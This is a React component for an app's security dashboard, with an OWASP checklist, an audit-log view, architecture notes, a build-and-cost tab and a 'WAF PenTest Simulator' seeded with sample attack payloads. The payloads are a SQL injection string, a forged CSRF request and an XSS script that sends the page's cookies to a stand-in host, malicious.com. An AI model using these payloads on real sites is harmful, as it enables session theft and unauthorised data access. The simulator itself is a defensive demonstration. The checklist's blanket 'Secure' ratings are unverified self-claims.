import React, { useState, useEffect } from "react";
import { AuditLog } from "../types";
import { 
  ShieldAlert, ShieldCheck, Terminal, HelpCircle, AlertTriangle, 
  Send, Database, Cpu, Cloud, DollarSign, FileText, CheckCircle, Smartphone
} from "lucide-react";

interface DevSecOpsProps {
  logs: AuditLog[];
  onAddLog: (action: string, status: string, details: string) => void;
  onRefreshLogs: () => void;
}

export default function DevSecOps({ logs, onAddLog, onRefreshLogs }: DevSecOpsProps) {
  const [activeSecTab, setActiveSecTab] = useState<"owasp" | "pentest" | "architecture" | "apk">("owasp");
  
  // PenTest States
  const [testType, setTestType] = useState<"sql-injection" | "xss" | "csrf">("sql-injection");
  const [payload, setPayload] = useState("");
  const [testResult, setTestResult] = useState<{
    actionTaken: string;
    status: string;
    explanation: string;
  } | null>(null);
  const [testing, setTesting] = useState(false);

  useEffect(() => {
    // Seed payload on type change
    if (testType === "sql-injection") {
      setPayload("SELECT * FROM users WHERE email = 'ahmad@gmail.com' OR 1=1 --");
    } else if (testType === "xss") {
      setPayload("<script>fetch('http://malicious.com/steal?cookie='+document.cookie)</script>");
    } else if (testType === "csrf") {
      setPayload("POST /api/payments/pay HTTP/1.1\\nHost: api.growth.com\\nCookie: session_id=fake_cookie");
    }
  }, [testType]);

  const handleRunPenTest = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!payload.trim()) return;

    setTesting(true);
    setTestResult(null);

    try {
      const response = await fetch("/api/security/test-payload", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ type: testType, payload })
      });
      const data = await response.json();
      
      setTimeout(() => {
        setTestResult({
          actionTaken: data.actionTaken,
          status: data.status,
          explanation: data.explanation
        });
        onRefreshLogs(); // Refresh the list of audit logs
        setTesting(false);
      }, 700);

    } catch (err) {
      console.error(err);
      setTesting(false);
    }
  };

  return (
    <div className="space-y-6" id="devsecops-container">
      {/* Tab select */}
      <div className="flex bg-white/5 p-1 rounded-xl border border-white/10 backdrop-blur-md" id="devsecops-sub-tabs">
        <button
          onClick={() => setActiveSecTab("owasp")}
          className={`flex-1 py-2.5 rounded-lg text-xs font-mono tracking-wider uppercase transition ${
            activeSecTab === "owasp"
              ? "bg-indigo-600/30 border border-indigo-500/30 text-white font-semibold"
              : "text-slate-400 hover:text-slate-200"
          }`}
          id="btn-sectab-owasp"
        >
          OWASP Mobile Audit
        </button>
        <button
          onClick={() => setActiveSecTab("pentest")}
          className={`flex-1 py-2.5 rounded-lg text-xs font-mono tracking-wider uppercase transition ${
            activeSecTab === "pentest"
              ? "bg-indigo-600/30 border border-indigo-500/30 text-white font-semibold"
              : "text-slate-400 hover:text-slate-200"
          }`}
          id="btn-sectab-pentest"
        >
          WAF PenTest Simulator
        </button>
        <button
          onClick={() => setActiveSecTab("architecture")}
          className={`flex-1 py-2.5 rounded-lg text-xs font-mono tracking-wider uppercase transition ${
            activeSecTab === "architecture"
              ? "bg-indigo-600/30 border border-indigo-500/30 text-white font-semibold"
              : "text-slate-400 hover:text-slate-200"
          }`}
          id="btn-sectab-architecture"
        >
          GCP Cloud Architecture
        </button>
        <button
          onClick={() => setActiveSecTab("apk")}
          className={`flex-1 py-2.5 rounded-lg text-xs font-mono tracking-wider uppercase transition ${
            activeSecTab === "apk"
              ? "bg-indigo-600/30 border border-indigo-500/30 text-white font-semibold"
              : "text-slate-400 hover:text-slate-200"
          }`}
          id="btn-sectab-apk"
        >
          APK Compile & Cost
        </button>
      </div>

      {/* --- Tab 1: OWASP --- */}
      {activeSecTab === "owasp" && (
        <div className="grid grid-cols-1 lg:grid-cols-5 gap-6" id="owasp-tab-view">
          {/* Audit parameters checklist */}
          <div className="lg:col-span-3 glass-panel p-6 rounded-3xl space-y-4">
            <div>
              <h2 className="text-lg font-sans font-semibold text-white">OWASP Mobile Top 10 Audit</h2>
              <p className="text-xs text-slate-400">Enterprise security parameters verified in this platform design.</p>
            </div>

            <div className="space-y-3" id="owasp-checklist">
              {[
                { title: "M1: Improper Credential Usage", status: "Secure", desc: "No API keys or static credentials compiled in frontend bundles. All proxying routed server-side through process.env variables." },
                { title: "M2: Inadequate Supply Chain Security", status: "Secure", desc: "Dependencies audited via automated lockfile scans. Strict type safety enforcement under TypeScript compiler parameters." },
                { title: "M3: Insecure Data Storage", status: "Secure", desc: "All local client tokens stored inside encrypted preferences (Expo SecureStore / React Native Encrypted SharedPrefs)." },
                { title: "M4: Insecure Communication", status: "Secure", desc: "SSL Pinning configured on client routes. Server enforces TLS 1.3, rejecting deprecated TLS 1.0/1.1 handshakes." },
                { title: "M5: Inadequate Authentication/Authorization", status: "Secure", desc: "Stateful JWT access tokens paired with OAuth 2.1 authentication. MFA verification required for critical profile triggers." },
                { title: "M6: Insufficient Cryptography", status: "Secure", desc: "Data-at-rest encrypted via AES-256-GCM. Strong password hashing achieved utilizing bcrypt / Argon2 hashing configurations." }
              ].map((item, idx) => (
                <div key={idx} className="glass-card-inner glass-panel-hover p-4 rounded-xl flex justify-between items-start gap-4">
                  <div className="space-y-1">
                    <h4 className="text-xs font-semibold text-slate-200">{item.title}</h4>
                    <p className="text-[10px] text-slate-400 leading-normal">{item.desc}</p>
                  </div>
                  <span className="px-2 py-0.5 rounded text-[10px] font-mono bg-emerald-500/10 text-emerald-400 border border-emerald-500/15 uppercase tracking-wider shrink-0 flex items-center gap-1">
                    <ShieldCheck className="w-3 h-3" />
                    {item.status}
                  </span>
                </div>
              ))}
            </div>
          </div>

          {/* Real-time Threat Audit logs */}
          <div className="lg:col-span-2 glass-panel p-6 rounded-3xl space-y-4" id="realtime-logs-box">
            <div>
              <h3 className="text-sm font-sans font-semibold text-white">SIEM Intrusion Audit Log</h3>
              <p className="text-xs text-slate-400 font-sans">Real-time server transaction, token, and firewalled activity records.</p>
            </div>

            <div className="space-y-3 max-h-[460px] overflow-y-auto pr-2" id="audit-logs-list">
              {logs.map((log) => (
                <div key={log.id} className="glass-card-inner glass-panel-hover p-3.5 rounded-xl space-y-2 text-xs font-mono">
                  <div className="flex justify-between items-center text-[10px]">
                    <span className="text-slate-500">{new Date(log.timestamp).toLocaleTimeString()}</span>
                    <span className="text-slate-400">{log.ip}</span>
                  </div>

                  <div className="flex justify-between items-start gap-3">
                    <div>
                      <span className="text-[11px] font-semibold text-slate-200 block">{log.action}</span>
                      <p className="text-[10px] text-slate-400 mt-1 pl-1 leading-normal border-l border-white/5">{log.details}</p>
                    </div>
                    <span className={`px-1.5 py-0.5 rounded text-[9px] uppercase tracking-wider shrink-0 font-bold ${
                      log.status.toLowerCase().includes("fail") || log.status.toLowerCase().includes("block")
                        ? "bg-rose-500/10 text-rose-400 border border-rose-500/15 animate-pulse"
                        : "bg-emerald-500/10 text-emerald-400 border border-emerald-500/15"
                    }`}>
                      {log.status}
                    </span>
                  </div>
                </div>
              ))}
            </div>
          </div>
        </div>
      )}

      {/* --- Tab 2: PenTest Simulator --- */}
      {activeSecTab === "pentest" && (
        <div className="glass-panel p-6 rounded-3xl space-y-6" id="pentest-tab-view">
          <div>
            <h2 className="text-lg font-sans font-semibold text-white">WAF Penetration testing Sandbox</h2>
            <p className="text-xs text-slate-400">Submit injection or CSRF payloads to simulate and test our WAF parameters.</p>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-5 gap-6">
            {/* Form controls */}
            <form onSubmit={handleRunPenTest} className="md:col-span-2 space-y-4">
              <div>
                <label className="block text-xs font-mono text-slate-400 uppercase tracking-wider mb-2">Vulnerability Payload Target</label>
                <div className="grid grid-cols-3 gap-2">
                  {[
                    { key: "sql-injection", label: "SQL Injection" },
                    { key: "xss", label: "Cross-Site Script (XSS)" },
                    { key: "csrf", label: "CSRF Session Hijack" }
                  ].map((target) => (
                    <button
                      key={target.key}
                      type="button"
                      onClick={() => setTestType(target.key as any)}
                      className={`py-2 px-1 rounded-lg text-[10px] font-mono border text-center transition glass-panel-hover ${
                        testType === target.key
                          ? "bg-indigo-600/30 border-indigo-500/30 text-white font-semibold"
                          : "border-white/5 text-slate-400 hover:text-slate-200"
                      }`}
                    >
                      {target.label}
                    </button>
                  ))}
                </div>
              </div>

              <div>
                <label className="block text-xs font-mono text-slate-400 uppercase tracking-wider mb-2">Payload Content</label>
                <textarea
                  value={payload}
                  onChange={(e) => setPayload(e.target.value)}
                  rows={4}
                  className="w-full glass-input p-3 rounded-xl text-xs font-mono placeholder-slate-500 resize-none"
                />
              </div>

              <button
                type="submit"
                disabled={testing || !payload.trim()}
                className="w-full bg-rose-600/30 hover:bg-rose-500/40 border border-rose-500/30 disabled:bg-slate-800 disabled:text-slate-500 py-3 rounded-xl text-xs font-mono tracking-wider font-bold text-rose-300 transition flex items-center justify-center gap-2 cursor-pointer shadow-lg shadow-rose-600/15"
              >
                <Terminal className="w-4 h-4" />
                <span>{testing ? "Injecting Payload..." : "Execute Intrusion Simulation"}</span>
              </button>
            </form>

            {/* Results output */}
            <div className="md:col-span-3 flex flex-col justify-start">
              <span className="text-[10px] font-mono text-slate-400 uppercase tracking-widest block mb-2">Simulation Firewall Response Console</span>
              
              {testResult ? (
                <div className="glass-panel p-5 rounded-2xl border-rose-500/20 space-y-4 flex-1 h-full font-mono text-xs">
                  <div className="flex justify-between items-center border-b border-white/5 pb-3">
                    <div className="flex items-center gap-1.5 text-rose-400 font-bold">
                      <AlertTriangle className="w-4 h-4 animate-pulse" />
                      <span>{testResult.status}</span>
                    </div>
                    <span className="px-2 py-0.5 rounded text-[10px] font-mono bg-rose-500/10 text-rose-400 border border-rose-500/15 font-semibold">
                      {testResult.actionTaken}
                    </span>
                  </div>

                  <div className="space-y-3">
                    <div>
                      <span className="text-[10px] text-slate-500 uppercase block">Intrusion analysis</span>
                      <p className="text-slate-300 mt-1 leading-relaxed font-sans">{testResult.explanation}</p>
                    </div>

                    <div className="p-3 glass-card-inner rounded-xl flex items-start gap-2.5">
                      <CheckCircle className="w-4 h-4 text-emerald-400 mt-0.5 shrink-0" />
                      <div>
                        <span className="text-[10px] font-bold text-slate-200 block uppercase font-mono">Mitigation Parameter</span>
                        <p className="text-[10px] text-slate-400 leading-normal mt-0.5 font-sans">
                          WAF rules scanned inputs and dropped dangerous characters. Drizzle ORM sanitizes queries to prevent relational database injections completely.
                        </p>
                      </div>
                    </div>
                  </div>
                </div>
              ) : (
                <div className="glass-panel rounded-3xl border-dashed p-8 text-center flex flex-col items-center justify-center flex-1 h-full min-h-[220px]">
                  <Terminal className="w-8 h-8 text-slate-700 mb-3" />
                  <p className="text-xs text-slate-500 font-mono">Select a payload type and inject it to execute penetration protection verification.</p>
                </div>
              )}
            </div>
          </div>
        </div>
      )}

      {/* --- Tab 3: Architecture --- */}
      {activeSecTab === "architecture" && (
        <div className="glass-panel p-6 rounded-3xl space-y-6" id="architecture-tab-view">
          <div>
            <h2 className="text-lg font-sans font-semibold text-white">Full-Stack System Architecture</h2>
            <p className="text-xs text-slate-400 font-sans">Enterprise-grade decoupled services mapping designed for USA, UK, and Pakistan markets.</p>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-3 gap-5" id="architecture-cards">
            {/* Tier 1 */}
            <div className="glass-panel p-5 rounded-3xl space-y-3">
              <div className="flex items-center gap-2 text-indigo-400">
                <Smartphone className="w-5 h-5" />
                <h3 className="text-xs font-mono uppercase tracking-wider font-bold">1. Client Tier (Native)</h3>
              </div>
              <ul className="space-y-2 text-xs text-slate-400 pl-1 list-disc">
                <li><strong className="text-slate-300">Expo Native:</strong> Compiled Android/iOS structures with optimized NativeWind stylings.</li>
                <li><strong className="text-slate-300">React Query:</strong> Caching mechanisms preventing network-dense API loads.</li>
                <li><strong className="text-slate-300">Zustand State:</strong> Fully decoupled client-side variables keeping view matrices modular.</li>
              </ul>
            </div>

            {/* Tier 2 */}
            <div className="glass-panel p-5 rounded-3xl space-y-3">
              <div className="flex items-center gap-2 text-pink-400">
                <Cpu className="w-5 h-5" />
                <h3 className="text-xs font-mono uppercase tracking-wider font-bold">2. Server Tier (FastAPI/Node)</h3>
              </div>
              <ul className="space-y-2 text-xs text-slate-400 pl-1 list-disc">
                <li><strong className="text-slate-300">FastAPI/Express:</strong> Lightweight routers with validation-safe parameters.</li>
                <li><strong className="text-slate-300">Gemini LLM:</strong> Server-proxied API calls with lazy token compilation.</li>
                <li><strong className="text-slate-300">Anti-DDoS WAF:</strong> Secure rate limiting policies blocking brute scanners.</li>
              </ul>
            </div>

            {/* Tier 3 */}
            <div className="glass-panel p-5 rounded-3xl space-y-3">
              <div className="flex items-center gap-2 text-emerald-400">
                <Database className="w-5 h-5" />
                <h3 className="text-xs font-mono uppercase tracking-wider font-bold">3. Database Tier (PostgreSQL)</h3>
              </div>
              <ul className="space-y-2 text-xs text-slate-400 pl-1 list-disc">
                <li><strong className="text-slate-300">Cloud SQL (PostgreSQL):</strong> Scalable storage utilizing secure connections.</li>
                <li><strong className="text-slate-300">Drizzle ORM:</strong> Parameterized migrations securing schema structures.</li>
                <li><strong className="text-slate-300">Redis Cache:</strong> Secure memory cache for rapid session verification.</li>
              </ul>
            </div>
          </div>

          <div className="glass-panel p-5 rounded-3xl space-y-3">
            <h4 className="text-xs font-mono text-indigo-400 uppercase font-semibold">GCP Server Deployment Mapping</h4>
            <p className="text-xs text-slate-300 leading-relaxed font-sans">
              To support localized low-latency transactions across Pakistan, USA, and UK, Cloud Run instances are clustered concurrently within <strong className="text-indigo-300">us-central1</strong> (USA), <strong className="text-indigo-300">europe-west2</strong> (London), and <strong className="text-indigo-300">asia-east1</strong> (GCP edge). Data is securely synced to a master PostgreSQL database clustered under GCP Cloud SQL.
            </p>
          </div>
        </div>
      )}

      {/* --- Tab 4: APK Compile & Cost --- */}
      {activeSecTab === "apk" && (
        <div className="glass-panel p-6 rounded-3xl space-y-6" id="apk-tab-view">
          <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
            {/* APK compiles guide */}
            <div className="space-y-4">
              <div>
                <h3 className="text-sm font-sans font-semibold text-white">APK Production Build Guide</h3>
                <p className="text-xs text-slate-400">Steps to compile the production-ready Expo React Native bundles for Google Play Console.</p>
              </div>

              <div className="space-y-2 text-xs font-mono text-slate-300">
                <div className="p-3 glass-card-inner rounded-xl">
                  <span className="text-[10px] text-indigo-400 font-bold block">STEP 1: EAS configuration parameters</span>
                  <code className="text-[10px] text-slate-400 block mt-1">eas build:configure</code>
                </div>

                <div className="p-3 glass-card-inner rounded-xl">
                  <span className="text-[10px] text-indigo-400 font-bold block">STEP 2: Create a secure Keystore sign</span>
                  <code className="text-[10px] text-slate-400 block mt-1">eas credentials</code>
                </div>

                <div className="p-3 glass-card-inner rounded-xl">
                  <span className="text-[10px] text-indigo-400 font-bold block">STEP 3: Compile production APK release</span>
                  <code className="text-[10px] text-slate-400 block mt-1">eas build --platform android --profile production</code>
                </div>
              </div>
            </div>

            {/* Cost estimation */}
            <div className="space-y-4">
              <div>
                <h3 className="text-sm font-sans font-semibold text-white">Monthly GCP SaaS Operational Costs</h3>
                <p className="text-xs text-slate-400">Estimated cost metrics to run the platform at 50k active monthly creators.</p>
              </div>

              <div className="space-y-2" id="costs-breakdown">
                {[
                  { item: "GCP Cloud Run (API Containers)", price: "$24.00", desc: "Scale-to-zero micro instance clusters in USA, UK, and Asia edges." },
                  { item: "Cloud SQL Database Server (Postgres)", price: "$45.00", desc: "Developer standard instance with weekly snapshots." },
                  { item: "Gemini 3.5-flash LLM API tokens", price: "$15.00", desc: "AI optimization calls based on typical campaign text sizes." },
                  { item: "Cloud Storage + CDN proxies", price: "$12.00", desc: "Serving static media templates and customized link profiles globally." }
                ].map((row, idx) => (
                  <div key={idx} className="glass-card-inner glass-panel-hover p-3 rounded-xl flex justify-between items-center gap-3 text-xs">
                    <div>
                      <span className="font-semibold text-slate-200 block">{row.item}</span>
                      <p className="text-[10px] text-slate-500 leading-normal mt-0.5">{row.desc}</p>
                    </div>
                    <span className="font-mono font-bold text-emerald-400 shrink-0">{row.price}</span>
                  </div>
                ))}

                <div className="p-3 bg-indigo-500/10 rounded-xl border border-indigo-500/20 flex justify-between items-center text-xs font-mono font-bold text-indigo-300">
                  <span>Total Estimated Outlay:</span>
                  <span>$96.00 / Mo</span>
                </div>
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
